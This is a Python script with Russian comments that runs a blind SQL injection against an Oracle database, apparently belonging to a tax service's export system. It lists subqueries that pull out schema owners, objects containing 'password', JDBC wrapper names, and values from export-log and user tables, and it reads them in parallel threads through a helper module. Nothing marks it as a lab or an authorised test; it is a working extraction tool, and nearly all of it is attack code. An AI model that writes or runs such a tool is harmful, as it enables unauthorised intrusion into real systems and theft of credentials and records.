"""Чтение владельцев и значений по слепому каналу: кто владеет JDBC-обёрткой,
в чьём исходнике есть «password», что лежит в журнале выгрузки МНС.

    python3 pass_read.py
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_all as pa  # noqa: E402

ROOT = pa.ROOT
OUT = os.path.join(ROOT, 'data', 'grp', 'pass_read.json')
LOG = os.path.join(ROOT, 'data', 'grp', 'pass_read.log')


def log(msg):
    with open(LOG, 'a', encoding='utf-8') as fh:
        fh.write('%s  %s\n' % (time.strftime('%H:%M:%S'), msg))
    print(msg, flush=True)


def save(doc):
    with open(OUT, 'w', encoding='utf-8') as fh:
        json.dump(doc, fh, ensure_ascii=False, indent=1)


TARGETS = [
    ('owner_jdbc', "(SELECT MIN(OWNER) FROM ALL_SOURCE WHERE INSTR(NAME,'JDBC')!=0)", 30),
    ('name_jdbc', "(SELECT MIN(NAME) FROM ALL_SOURCE WHERE INSTR(NAME,'JDBC')!=0)", 40),
    ('owner_password_src', "(SELECT MIN(OWNER) FROM ALL_SOURCE WHERE INSTR(TEXT,'assw')!=0)", 30),
    ('name_password_src', "(SELECT MIN(NAME) FROM ALL_SOURCE WHERE INSTR(TEXT,'assw')!=0)", 40),
    ('owner_password_obj', "(SELECT MIN(OWNER) FROM ALL_SOURCE WHERE INSTR(NAME,'PASSWORD')!=0)", 30),
    ('owner_user_obj', "(SELECT MIN(OWNER) FROM ALL_SOURCE WHERE INSTR(NAME,'USER')!=0)", 30),
    ('export_user_name', "(SELECT MIN(USER_NAME) FROM EXPORT000087)", 60),
    ('export_user_dir', "(SELECT MIN(USER_DIRECTORY) FROM EXPORT000087)", 60),
    ('export_file_name', "(SELECT MIN(USER_FILE_NAME) FROM EXPORT000087)", 60),
    ('mns04005_vuser', "(SELECT MIN(VUSER) FROM MNS04005)", 40),
    ('tpu11010_nkey', "(SELECT MIN(NKEY) FROM TPU11010)", 40),
]


def main():
    budget = 900.0
    args = sys.argv[1:]
    for i, arg in enumerate(args):
        if arg == '--budget' and i + 1 < len(args):
            budget = float(args[i + 1])
    pa.DEADLINE[0] = time.time() + budget
    doc = {}
    if os.path.exists(OUT):
        with open(OUT, encoding='utf-8') as fh:
            doc = json.load(fh)
    doc.setdefault('values', {})
    started = time.time()

    def one(item):
        key, expr, maxlen = item
        mode, form = pa.pick_mode(expr)
        if mode is None:
            return key, 'не помещается ни одна форма условия'
        try:
            with ThreadPoolExecutor(max_workers=6) as pool:
                return key, pa.read_value(expr, pool, mode, maxlen=maxlen)
        except Exception as exc:  # noqa: BLE001
            return key, 'ошибка: %s' % str(exc)[:70]

    # два чтения параллельно: каждое — по шесть позиций сразу
    with ThreadPoolExecutor(max_workers=2) as outer:
        for key, value in outer.map(one, TARGETS):
            doc['values'][key] = value
            log('  %-20s → %r' % (key, value))
            save(doc)

    doc['requests'] = pa.STATS['requests']
    doc['seconds'] = round(time.time() - started, 1)
    save(doc)
    log('итого: запросов %d, %.1f s → %s' % (doc['requests'], doc['seconds'], OUT))


if __name__ == '__main__':
    main()
